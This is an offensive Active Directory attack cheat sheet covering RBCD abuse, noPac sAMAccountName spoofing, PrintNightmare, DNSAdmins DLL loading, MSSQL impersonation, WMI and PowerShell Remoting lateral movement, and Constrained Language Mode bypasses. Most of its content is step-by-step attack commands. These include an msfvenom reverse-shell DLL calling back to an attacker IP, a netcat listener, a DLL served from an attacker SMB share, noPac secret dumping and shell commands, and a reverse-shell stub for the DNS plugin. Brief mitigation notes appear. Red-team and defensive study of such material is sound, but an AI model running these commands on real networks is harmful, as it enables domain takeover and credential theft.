Resource-Based Constrained Delegation (RBCD) was introduced with Windows Server 2012 R2; it adds more flexibility and granular control on the permission delegation by mean of the `msDS-AllowedToActOnBehalfOfOtherIdentity`.

- Differently from Constrained Delegation's `msDS-AllowedToDelegateTo`, which is set on the **delegating service account**, the `msDS-AllowedToActOnBehalfOfOtherIdentity` **is set on the target service**.
- `msDS-AllowedToActOnBehalfOfOtherIdentity` it's a security descriptor that controls which front-end service can use **S4U2Proxy** to request tickets for users to access the target service.
- Unlike traditional **Constrained Delegation**, this does not require Domain Admin rights—it **can be modified by the owner of the target service**.
- If `msDS-AllowedToActOnBehalfOfOtherIdentity` is set on a **computer account**, delegation is allowed to any service running on that machine. If it is set on a **service account**, only that specific service can receive the delegated authentication.

**The attack**: Since no Domain Admins privileges are required, when a user has `GenericWrite` or `WriteAccountRestrictions` permissions (or is the owner) of a target service/machine account, it’s possible to modify its `msDS-AllowedToActOnBehalfOfOtherIdentity` attribute so that it contains another attacker controlled computer object.

Attacking a **machine account**:

1. An attacker compromises a domain user with enough privileges for the target host.
2. The attacker creates his own machine account (or compromises an existing one). When doing this, consider the `msDS-MachineAccountQuota` on the domain object; this defines the max number of machine account that is possible to add to a domain.
3. The attacker modifies the `msDS-AllowedToActOnBehalfOfOtherIdentity` attribute on the targeted machine account, adding his newly created machine account.
4. The attacker performs `S4U2Self` as the controlled machine account
5. The attacker performs `S4U2Proxy` to the target service.
6. The attacker uses the TGS to authenticate against the target host as Administrator.

**Note**: RBCD works **across domain trusts**!

After patching **CVE-2020-17049** and **CVE-2020-16996**, members of Protected Users group are not vulnerable to delegation even though the "sensitive and cannot be delegated" flag is disabled. However, the native `Administrator` account (RID 500) **doesn't benefit from that restriction**, even if it's added to the Protected Users group!
Moreover, this allows to perform pass-the-hash attacks for user `Administrator` even though this is not possible for other Protected Users members.

Enumerate machine quota:

```powershell
# PowerView
Get-DomainObject -Identity "DC=<domain_component>,DC=<domain_component>?>" -Domain <target domain> -DomainController <target dc> | select ms-ds-machineaccountquota

# AD Module
Get-ADDomain | Select-Object -ExpandProperty DistinguishedName | Get-ADObject -Properties 'ms-DS-MachineAccountQuota' 
```

Enumerate machine quota remotely with `NetExec`:

```shell
nxc ldap <target dc> -d <target domain> -u <username> -p <password> -M maq
```

Enumerate workstations' `msDS-AllowedToActOnBehalfOfOtherIdentity`:

```powershell
# PowerView
Get-NetComputer | Select-Object -Property name, msds-allowedtoactonbehalfofotheridentity* | Where -Property msds-allowedtoactonbehalfofotheridentity -NE -Value $null

# AD Module
Get-ADComputer -Properties PrincipalsAllowedToDelegateToAccount -Filter *
```

Enumerate workstations' `msDS-AllowedToActOnBehalfOfOtherIdentity` remotely with Impacket's `rbcd`:

```shell
rbcd.py -delegate-to '<target machine account>$' -dc-ip '<dc ip>' -action 'read' '<domain>'/'<username>':'<password>'
```

Add a new machine account to the domain:

```powershell
# AD Module
$Password = ConvertTo-SecureString "<password>" -AsPlainText -Force
New-ADComputer -Name "<name>" -SamAccountName "<name>$" -Path "CN=Computers, DC=<domain_component>,DC=<domain_component>?>'" -UserPrincipalName "<sam account name>$@<domain>" -Enabled $true  -AccountPassword $Password
```

Add a new machine account to the domain remotely with Impacket's `addcomputer`:

```shell
impacket-addcomputer -computer-name '<name>$' -computer-pass '<password>' -dc-host <target dc> '<domain>/<username>:<password>'
```

Add controlled machine account to target's `msDS-AllowedToActOnBehalfOfOtherIdentity`. Requires a user with enough privileges:

```powershell
# AD Module
Set-ADComputer <target computer> -PrincipalsAllowedToDelegateToAccount '<controlled machine account>$'
```

Add controlled machine account to target's `msDS-AllowedToActOnBehalfOfOtherIdentity` remotely with Impacket's `rbcd`. Requires a user with enough privileges:

```shell
rbcd.py -delegate-from '<controlled machine account>$' -delegate-to '<target machine account>$' -dc-ip '<dc ip>' -action 'write' '<domain>'/'<username>':'<password>'
```

Create a machine account and add it to `msDS-AllowedToActOnBehalfOfOtherIdentity` using relayed credentials with Impacket's `ntlmrelayx`:

```shell
ntlmrelayx -t ldaps://<target dc> -smb2support --add-computer <computer name> --delegate-access
```

Request a Service Ticket with the controlled machine account on behalf of Administrator for the target machine with `Rubeus`:

```shell
# First request a TGT
Rubeus.exe asktgt /user:"<controlled machine account>$" /password:<password> /nowrap

# Use TGT to obtain a forwardable TGS
Rubeus.exe s4u /nowrap /impersonateuser:"administrator" /msdsspn:"host/<target host>" /altservice:cifs,ldap /domain:"<domain>" /user:"<controlled machine account>$" /ticket:<ticket from previous command>
```

Request a Service Ticket with the controlled machine account on behalf of Administrator for the target machine remotely with Impacket's `getST`:

```shell
getST.py -spn 'cifs/<target host>' -impersonate Administrator -dc-ip '<dc ip>' '<domain>/<controlled machine account>$:<password>'
```

Use the resulting ticket in a [Pass-the-Ticket](#pass-the--attacks) attack.

Cleanup:

```powershell
# AD Module
Set-ADComputer <target machine> -PrincipalsAllowedToDelegateToAccount $Null 
Remove-ADComputer -Identity '<controlled machine DN>'
```

Cleanup with Impacket's `rbcd` and `addcomputer`:

```shell
impacket-rbcd -delegate-from '<controlled machine account>$' -delegate-to '<target machine account>$' -dc-ip '<dc ip>' -action 'flush' '<domain>'/'<username>':'<password>'

impacket-addcomputer -computer-name '<name>$' -computer-pass '<password>' -dc-host <target dc> '<domain>/<username>:<password>' -delete
```

### Mitigations

- Limit Domain Admin and Administrator logins to non DC servers or to specific servers.
- Set the `Account is sensitive and cannot be delegated` attribute for privileged accounts.

## sAMAccountName (nopac)

This attack is possible when the following CVEs are present:

- **CVE-2021-42278 - Name impersonation**: No validation process exists for computer accounts name to have a trailing `$`.
- **CVE-2021-42287 - KDC bamboozling**: When requesting a service ticket with a TGT, the KDC will search for the user's `sAMAccountName` requesting the ticket. If this is not found, a `$` is appended to the username and searched again. 


```quote
# https://www.thehacker.recipes/ad/movement/kerberos/samaccountname-spoofing
What happens is that if a TGT is obtained for bob, and the bob user gets removed, using that TGT to request a service ticket for another user to himself (S4U2self) will result in the KDC looking for bob$ in AD. If the domain controller account bob$ exists, then bob (the user) just obtained a service ticket for bob$ (the domain controller account) as any other user 🤯.
```

This attack can be conducted in two ways:

- Abusing a Machine Account
- Abusing a User Account

### sAMAaccountName Spoofing - Abusing a Machine Account

The attack is the following:

1. Create a machine account (taking in account the machine quota of the DC).
2. Since the creator of a machine account has full control on it, remove any SPN that refers it actual name from the `servicePrincipalName` field.
3. Change the machine account name to that of a Domain Controller without the trailing `$` (CVE-2021-42278).
4. Request a TGT.
5. Restore the original account name.
6. Request a TGS on behalf of a domain admin using the previously obtained TGT with S4U2self. The KDC will perform S4U2self as if the requesting user is the domain controller account.
7. Use the TGS.

### sAMAaccountName Spoofing - Abusing a User Account

The attack is the same as for Machine Account but at least a `WriteProperty` permission is required on the controlled user's `sAMAaccountName` in order to edit its value. Moreover, the user account password or hash is necessary to obtain the TGT.

Check if DC is vulnerable to CVE-2021-42278 and CVE-2021-42287 and its machine quota:

```shell
nxc smb <target DC> -u '<username>' -p '<password>' -M nopac
nxc smb <target DC> -u '<username>' -p '<password>' -M maq
```

Add computer to the DC with Impacket's `addcomputer`:

```shell
impacket-addcomputer -computer-name '<new computer name>$' -computer-pass '<password>' -dc-host <DC hostname> -domain-netbios <DC netbios> '<domain>/<username>:<password>'
```

Cleanup computer object's SPNs (shouldn't be necessary when creating the computer with impacket's `addcomputer`) with [addspn](https://github.com/dirkjanm/krbrelayx):

```shell
python3 addspn.py --clear -t '<new computer name>$' -u '<domain>\<username>' -p '<password>' '<DC IP/hostname>'
```

Rename the machine using [renameMachine.py](https://github.com/fortra/impacket/blob/b4fbcf9196e9b6098edae0ae7794005d2e138ccd/examples/renameMachine.py):

```shell
python3 renameMachine.py -current-name '<new computer name>$' -new-name '<target DC name without $>' -dc-ip '<DC ip>' '<domain>'/'<username>':'<password>' 
```

Request TGT for the renamed machine with Impacket's `getTGT`:

```shell
impacket-getTGT -dc-ip '<DC ip>' '<domain>'/'<renamed computer name>':'<password>'
```

Restore the new machine name using `renameMachine` or delete it with Impacket's `addcomputer`.

Use received TGT to request a TGS to the KDC:

```shell
export KRB5CCNAME=<target DC name without $>.ccache
impacket-getST -self -impersonate 'Administrator' -altservice 'cifs/<domain FQDN>' -k -no-pass -dc-ip '<DC ip>' '<domain>'/'<target DC name without $>'
```

Use then the received TGS to authenticate as Domain Administrator.

Perform the whole attack automatically with [noPac]():

```shell
# Request TGS
python3 noPac.py <domain>/<username>:<password> -dc-ip <DC ip> --impersonate Administrator

# Dump Secrets
python3 noPac.py <domain>/<username>:<password> -dc-ip <DC ip> --impersonate Administrator -dump

# Open shell
python3 noPac.py <domain>/<username>:<password> -dc-ip <DC ip> --impersonate Administrator -shell
```

**Note**: remember to delete created machine account with administrative privileges if used user has not enough permissions.

## PrintNightmare (CVE-2021-34527)

This vulnerability allows to achieve **RCE** when remote connection is allowed or at least **local privilege escalation** otherwise.

Vulnerable functions are functions `RpcAddPrinterDriverEx` and `RpcAddPrinterDriver` that allow remote driver installation by users.

The attack (from [TheHackerRecipes](https://www.thehacker.recipes/ad/movement/print-spooler-service/printnightmare)):

1. A mischievious driver (a DLL file) is hosted on a SMB share.
2. The client creates a [`DRIVER_INFO_2`](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-rprn/39bbfc30-8768-4cd4-9930-434857e2c2a2) object containing the path to the attacker's DLL and passes it into the DRIVER_CONTAINER object.
3. The client calls [`RpcAddPrinterDriverEx`](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-rprn/b96cc497-59e5-4510-ab04-5484993b259b) with the `DRIVER_CONTAINER` to load the attacker's DLL into the server's dynamic library and with multiple bit values within the `dwFileCopyFlags` in order to bypass the `SeLoadDriverPrivilege` privilege verification by the server.
4. The attacker's DLL is executed on the server within `SYSTEM` context.

Check if RPC pipes are enabled with Impacket's `rpcdump`:

```shell
impacket-rpcdump @<target> | grep -e 'MS-RPRN|MS-PAR'
```

Check if target is vulnerable with [PrintNightmare](https://github.com/ly4k/PrintNightmare):

```shell
printnightmare.py -check '<user>:<password>@<target>'
```

Check if target is vulnerable with `NetExec`:

```shell
nxc smb <target> -user <user> -p <password> -M printnightmare
```

Generate a reverse shell DLL with `msfvenom` (easily blocked by AV - better use a custom payload - see [Misc - DLLs](#dlls)):

```shell
msfvenom -f dll -p windows/x64/shell_reverse_tcp LHOST=<attacker ip> LPORT=<attacker port> -o <output path>
```

Start a SMB server with Impacket's `smbserver`:

```shell
smbserver.py -smb2support "<share name>" <share path>
```

Start the reverse shell listener:

```shell
nc -lvnp <listening port>
```

Run `PrintNightmare` exploit:

```shell
# Remote DLL
printnightmare.py -dll '\\<attacker smb server>\<share name>\<dll name>' '<user>:<password>@<target>' [-name '<Custom driver name>']

# Local DLL
printnightmare.py -dll '<dll path>' '<user>:<password>@<target>' [-name '<Custom driver name>']
```

List current printer drivers with `PrintNightmare`:

```shell
printnightmare.py -list '<user>:<password>@<target>'
```

Delete printer driver with `PrintNightmare`:

```shell
printnightmare.py -delete -name '<driver name>' '<user>:<password>@<target>'
```

Take also a look to:

- [SharpPrintNightmare](https://github.com/cube0x0/CVE-2021-1675/tree/main/SharpPrintNightmare/SharpPrintNightmare)

## DNSAdmins

Users member of the DNSAdmins group are allowed to load arbitrary DLL plugins for the DNS server. This DLL gets loaded by the `dns.exe` process; this process is the DNS server service (generally running on a DC) and runs with **SYSTEM** level privileges.

- The loaded DLL will run with the same level of privileges!
- The value for `ServerLevelPluginDll` at registry `HKLM\SYSTEM\CurrentControlSet\Services\DNS\Parameters` will contain the path to the DLL.

By performing a DLL injection attack, it could be possible to escalate privileges to Domain Admin when the DC serves as DNS.

Note: in order to restart the DNS service, the DNSAdmins group must have the privileges to restart the DNS service; by default, this group **CANNOT** restart DNS service.

References:

- [https://medium.com/@esnesenon/feature-not-bug-dnsadmin-to-dc-compromise-in-one-line-a0f779b8dc83](https://medium.com/@esnesenon/feature-not-bug-dnsadmin-to-dc-compromise-in-one-line-a0f779b8dc83)

Enumerate the members of the DNSAdmins group:

```powershell
# PowerView
Get-NetGroupMember -GroupName "DNSAdmins"

# AD Module
Get-ADGroupMember -Identity DNSAdmins
```

Load the DLL to the target DNS service - **requires RSAT with DNS Server Tools installed**:

```powershell
dnscmd <target server> /config /serverlevelplugindll \\<attacker controlled smb share>\<path to dll>

# Or, alternatively
$dnsettings = Get-DnsServerSetting -ComputerName <target server> -Verbose -All
$dnsettings.ServerLevelPluginDll = "\\<attacker controlled smb share>\<path to dll>"
Set-DnsServerSetting -InputObject $dnsettings -ComputerName <target server> -Verbose
```

Note: `<target server>` generally is the DC.

Stop and restart the DNS service (compromised user must have enough privileges):

```shell
sc \\<target server> stop dns
sc \\<target server> start dns
```

Here can be found a template for the DLL: [dns-exe-persistence](https://github.com/dim0x69/dns-exe-persistance).

- Edit the function `DnsPluginInitialize` in the file `Win32Project1.cpp`
- In order to not crash the DNS server, **run any reverse shell in a separate thread**!

```c++
DNS_PLUGIN_API int DnsPluginInitialize(PVOID a1, PVOID a2) {
	HANDLE h;
	DWORD threadId;
	h = CreateThread(0, 0, RevShellFunction, 0, 0, &threadId);
	return 0;
}
```

## MSSQL Server

In Microsoft SQL server it's important to distinguish a **login** from a **user**:

- A **login** is at the **server level** and is used to authenticate a user to SQL Server. It verifies who the user is (**Authentication**). It exists at the **SQL Server instance level**.
- A **user** is at the **database level** and is associated with a login. It defines what a user can do inside a specific database **(Authorization)**. Exists within a **particular database**.

In Microsoft SQL Server, **impersonation** is a security feature that allows one user or process to **execute statements as if they were another user**.

- This is typically done using the `EXECUTE AS` statement, when impersonation is active.

Impersonation can happen in two different contexts:

- **EXECUTE AS USER**: Impersonates a **database user**.
- **EXECUTE AS LOGIN**: Impersonates a **server-level login**.

An attacker could abuse misconfigurations on impersonation permissions to escalate privileges on the DB and potentially achieving command execution.

- The impact of this security issue is aggravated if its also possible to abuse [MSSQL Database Links](#mssql-database-links), moving laterally to other domains.

Connect to a SQL server with Impacket's `mssqlclient`:

```shell
impacket-mssqlclient <domain>/<user>:<password>@<target host> -windows-auth
```

`mssqlclient` commands:

```mssqlclient
lcd {path}                 - changes the current local directory to {path}  
   exit                       - terminates the server process (and this session)  
   enable_xp_cmdshell         - you know what it means  
   disable_xp_cmdshell        - you know what it means  
   enum_db                    - enum databases  
   enum_links                 - enum linked servers  
   enum_impersonate           - check logins that can be impersonated  
   enum_logins                - enum login users  
   enum_users                 - enum current db users  
   enum_owner                 - enum db owner  
   exec_as_user {user}        - impersonate with execute as user  
   exec_as_login {login}      - impersonate with execute as login  
   xp_cmdshell {cmd}          - executes cmd using xp_cmdshell  
   xp_dirtree {path}          - executes xp_dirtree on the path  
   sp_start_job {cmd}         - executes cmd using the sql server agent (blind)  
   use_link {link}            - linked server to use (set use_link localhost to go back to local or use_link .. to get back one step)  
   ! {cmd}                    - executes a local shell cmd  
   show_query                 - show query  
   mask_query                 - mask query
```

Connect to a SQL Server with `NetExec`:

```shell
nxc mssql <target> -u <user> -p <password>
```

Execute a query  with `NetExec`:

```shell
nxc mssql <target> -u <user> -p <password> --query <query>
```

Execute a shell command  with `NetExec` (`xp_cmdshell` privileges required):

```shell
nxc mssql <target> -u <user> -p <password> --query <query>
```

Enumerate impersonate privileges with `NetExec`:

```shell
nxc mssql <target> -u <user> -p <password> -M mssql_priv
```

List more module available for users with admin privileges on the DB with `NetExec`:

```shell
nxc mssql <target> -u <user> -p <password> -L
```

## Windows Management Instrumentation (WMI)

Windows Management Instrumentation (WMI) is a powerful framework provided by Microsoft for managing and accessing data about a wide range of Windows operating system components. It enables developers, administrators, and scripts to interact with the underlying system in a standardized way, allowing them to monitor, configure, and query system information efficiently.

-  **System Management**: WMI can query hardware and software configurations, manage system processes, and retrieve performance data.
- **Scripting Support**: Administrators can use WMI in scripting languages such as PowerShell, VBScript, or Python to automate tasks.
-  **Standardized Interface**: It uses a unified object model and supports various protocols, making it a consistent tool for management tasks.
- **Extensibility**: Developers can extend WMI by creating custom providers to expose additional data or manage new resources.

WMI uses a repository of classes that describe different system resources. These classes are organized into namespaces (e.g., `root\CIMv2`). Some common classes include:

- `Win32_OperatingSystem`: Provides information about the OS.
- `Win32_Process`: Manages and queries running processes.
- `Win32_Service`: Interacts with system services.

A WMI session can be established using one of the following protocols:

- **DCOM**: RPC over IP will be used for connecting to WMI. This protocol uses port 135/TCP and ports 49152-65535/TCP (DCERPC).
- **Wsman**: WinRM will be used for connecting to WMI. This protocol uses ports 5985/TCP (WinRM HTTP) or 5986/TCP (WinRM HTTPS).

WMI can be used by an attacker to perform lateral movement by executing commands, creating services or scheduled tasks on remote targets.

Run remote process (from cmd):

```shell
wmic.exe /user:<username> /password:<password> /node:<target computer> process call create "<command>" 
```



Create a `PSCredential` object with the credentials of a compromised user to be used to create a persistent WMI session:

```powershell
$sPassword = ConvertTo-SecureString <password> -AsPlainText -Force;
$psCredential = New-Object System.Management.Automation.PSCredential <username>, $sPassword;
```

Create a persistent WMI session to be used to run command on the remote target or create services:

```powershell
# Set the session options like the protocol to be used
$SessionOptions = New-CimSessionOption -Protocol DCOM
# Create the session
$Session = New-Cimsession -ComputerName <target computer> -Credential $psCredential -SessionOption $SessionOptions -ErrorAction Stop
```

Run remote process:

```powershell
Invoke-CimMethod -CimSession $Session -ClassName Win32_Process -MethodName Create -Arguments @{CommandLine = "<command>" }
```

Create service to a remote target:

```powershell
Invoke-CimMethod -CimSession $Session -ClassName Win32_Service -MethodName Create -Arguments @{ Name = "<service name>"; DisplayName = "<service full name>"; PathName = "<command>"; ServiceType = [byte]::Parse("16"); StartMode = "<start mode>" }
```

where:

- `StartMode`: can be one of those specified [here](https://learn.microsoft.com/en-us/dotnet/api/system.serviceprocess.servicestartmode?view=net-9.0-pp) 
- `ServiceType`: can be one of those specified [here](https://learn.microsoft.com/en-us/dotnet/api/system.serviceprocess.servicetype?view=net-9.0-pp); value `16` corresponds to service type `Win32OwnProcess` which indicates that the service will run in a new process.

Manage the service (start, stop and delete):

```powershell
$Service = Get-CimInstance -CimSession $Session -ClassName Win32_Service -filter "Name LIKE '<service name>'"

# Start Service
Invoke-CimMethod -InputObject $Service -MethodName StartService

# Stop Service
Invoke-CimMethod -InputObject $Service -MethodName StopService

# Delete Service
Invoke-CimMethod -InputObject $Service -MethodName Delete
```

Create a scheduled task to remote target:

```powershell
# Create task action object
$actionObj = New-ScheduledTaskAction -CimSession $Session -Execute <command without arguments> -Argument <command arguments>

# Create scheduled task
Register-ScheduledTask -CimSession $Session -Action $Action -User "NT AUTHORITY\SYSTEM" -TaskName "<task name>"

# Start Scheduled task
Start-ScheduledTask -CimSession $Session -TaskName "<task name>"

# Remove scheduled task
Unregister-ScheduledTask -CimSession $Session -TaskName "<task name>"
```

Install MSI package on remote target (requires Local Administrator privileges):

```powershell
# Using powershell
Invoke-CimMethod -CimSession $Session -ClassName Win32_Product -MethodName Install -Arguments @{PackageLocation = "<package location>"; Options = ""; AllUsers = $false}

# or with old wmic
wmic.exe /node:<target computer> /user:<domain\user> product call install PackageLocation=<package location>
```

## PowerShell Remoting

Enabled by default on Windows Server 2012 onwards.

- If not, it can be enabled with `Enable-PSRemoting`. This operation requires local Administrator privileges.

Generally, it requires Administrator privileges on the target machine\* :

- The shell will have elevated privileges.

\*Note: Administrator privileges are required only on the target machine, not on the machine where the commands are being executed.
 
 By default, PSRemoting listeners run on default ports:
 
  - 5985 for http
  - 5986 for https

A PSRemoting session runs in a new `wsmprovhost` process.

There are two different kinds of PSRemoting:

- **One-to-One**: Consists into interactively logging to another computer - (using `New-PSSession` or `Enter-PSSession`).
- **One-to-Many**: Consists into executing parallel commands or scripts on multiple machines - (using `Invoke-Command`).

The one-to-many approach allows to run commands and scripts on:

-  multiple remote computers,
- on disconnected sessions (v3)
- as background job and more.

When using an "attacking" Windows machine that is **NOT** joined to the target domain, it's necessary to add the target host to WinRM's `TrustedHosts`:

```powershell
# Add All
Set-Item WSMan:localhost\client\trustedhosts -value *
# Add All from specific domain
Set-Item WSMan:\localhost\Client\TrustedHosts *.yourdomain.local
# Add specific host
Set-Item WSMan:\localhost\Client\TrustedHosts host.yourdomain.local -Concatenate
```

Check if target has PowerShell Remoting enabled:

```powershell
[bool](Test-WSMan -ComputerName '<computer name>' -ErrorAction SilentlyContinue)
```

Open a remote interactive session (one-to-one approach):

```Powershell
# Stateless Session
Enter-PSSession -Computer <target computer>

winrs.exe -u:<username> -p:<password> -r:<target computer> cmd

# Using credentials in memory
winrs.exe -r:<target computer> cmd

# Stateful Session
# Create a remote session
$securePassword = ConvertTo-SecureString <password> -AsPlainText -Force; 
$credential = New-Object System.Management.Automation.PSCredential <username>, $sPassword;
$sess = New-PSSession -ComputerName <target computer> -Credential $credential

#  Load script functions to the remote Session target
Invoke-Command -FilePath <script path> -Session $sess

# Execute commands on the remote session
Invoke-Command -ScriptBloack {<commands>} -Session $sess

# Interactively access the remote session
Enter-PSSession -Session $sess
```

Run command/scripts on multiple targets (one-to-many approach):

```powershell
# Execute commands or scriptblocks
Invoke-Command -Scriptblock {<commands>} -ComputerName <list_of_servers> # Use (Get-Content <file with list of servers>) in order to get the list from a file
# Execute locally loaded function
Invoke-Command -Scriptblock {function:<function name>} -ComputerName <list_of_servers>

# Execute scripts from files
Invoke-Command -FilePath <Script path> -ComputerName <list_of_servers>
```

\*Note: when running commands/scripts with `Invoke-Command` it could happen that the target as the `LanguageMode` set to `ConstrainedLanguage`:

- If that's the case, then various functionalities will be blocked - see [there](https://devblogs.microsoft.com/powershell/powershell-constrained-language-mode/). Only core *cmdlets* will be available.

Install dependencies on Linux:

```shell
sudo pwsh -Command 'Install-Module -Name PSWSMan'
sudo pwsh -Command 'Install-WSMan'
sudo apt install gss-ntlmssp
```


If receiving the following error when running `Enter-PSSession` or similar:

```quote
The WinRM client  cannot process the request. If the authentication scheme is different from Kerberos, or if the client computer is not   joined to a domain, then HTTPS transport must be used or the destination machine must be added to the TrustedHosts      configuration setting. Use winrm.cmd to configure TrustedHosts. Note that computers in the TrustedHosts list might not  be authenticated. You can get more information about that by running the following command: winrm help config. For      more information, see the about_Remote_Troubleshooting Help topic. 
```

Add the the target host to the TrustedHosts as follows:

```powershell
Enable-PSRemoting -SkipNetworkProfileCheck
Set-Item WSMan:\localhost\Client\TrustedHosts -Value "<target host>" -Concatenate
```

Useful Resources:

- [PSRemoting - Linux to Windows](https://thomask.sdf.org/blog/2019/12/15/linux-windows-powershell-remoting-troubleshooting.html)
- [PowerShell Constrained Language Mode](https://devblogs.microsoft.com/powershell/powershell-constrained-language-mode/)

### Constrained Language Mode Bypasses

**Constrained Language Mode** is enabled by setting the `__PSLockdownPolicy` environment variable to the value `4`.

- Having access to the system with enough privileges to change environment variables allow to bypass the **Constrained Language Mode** by removing the `__PSLockdownPolicy` variable.
- If it's possible to downgrade to PowerShell 2.0, it's possible to bypass the **Constrained Language Mode** by opening a downgraded PowerShell session: `powershell -version 2`
- If the script to run filename or the path where it's located contains the string `system32`, it will run in **Full Language Mode**.

\*Note: Constrained Language Mode will also block tools such as mimikatz.

Useful resources:

- [Constrained Language Mode Bypass When \_\_PSLockDownPolicy Is Used](https://www.blackhillsinfosec.com/constrained-language-mode-bypass-when-pslockdownpolicy-is-used/)
## Defense

- Prevent or limit login for Domain Admins to any other machine other than the Domain Controllers.
- Never run a service with Domain Admin privileges when it's strictly unnecessary. Prefer a service account with privileges limited in respect of **least privilege principle**.
- Use Temporary Group Membership when it's necessary to temporarily add a user to a group with higher privileges; this feature allows to define a time span in which the membership is held for the user. 
	- This helps prevent forgetting to remove the user when it's no more necessary for it to be part of the higher privileges group.
	- `Add-ADGroupMember -Identity <group> -Members <user> -MemberTimeToLive (New-TimeSpan -Minutes 20)`
